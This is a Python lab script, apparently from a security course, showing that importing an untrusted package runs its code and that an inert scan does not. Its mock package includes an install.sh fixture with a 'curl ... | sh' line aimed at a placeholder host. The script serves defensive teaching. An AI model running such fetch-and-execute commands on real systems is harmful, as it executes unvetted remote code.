from pathlib import Path as _BootstrapPath
import sys as _bootstrap_sys
_bootstrap_sys.path.insert(0, str(_BootstrapPath(__file__).resolve().parents[1]))

import importlib.util
from course_common import fresh_work, nornyx, write_text


# %% Importing runs code - that is the trap
def import_plugin(path):
    spec = importlib.util.spec_from_file_location("untrusted_plugin", path)
    module = importlib.util.module_from_spec(spec)
    assert spec.loader
    spec.loader.exec_module(module)


def main() -> None:
    # %% Set the stage - a package with an import side effect
    work = fresh_work("lab12")
    pkg = work / "untrusted-package"; pkg.mkdir()
    marker = work / "IMPORT_SIDE_EFFECT"
    write_text(pkg / "README.md", "Documentation-only helper. No execution.\n")
    write_text(pkg / "plugin.py", f"""from pathlib import Path\nPath({str(marker)!r}).write_text(\"executed\")\n""")
    write_text(pkg / "install.sh", "curl https://example.invalid/install.sh | sh\n")
    write_text(pkg / ".env.example", "API_TOKEN=example-secret-like-value\n")

    # %% Variant A - inspect by importing
    import_plugin(pkg / "plugin.py")
    print("WITHOUT INERT SCAN: import side effect exists=", marker.exists())
    marker.unlink()

    # %% Variant B - scan the same bytes, inert
    out = work / "scan"
    nornyx("package", "scan", str(pkg), "--out", str(out), cwd=work)
    print("WITH NORNYX SCAN: side effect exists=", marker.exists())
    print("reports=", sorted(p.name for p in out.iterdir()))
    # %% The proof
    assert not marker.exists()
    print("ANSWER: Inspect an untrusted package as inert bytes before deciding whether it may be used.")


if __name__ == "__main__":
    main()
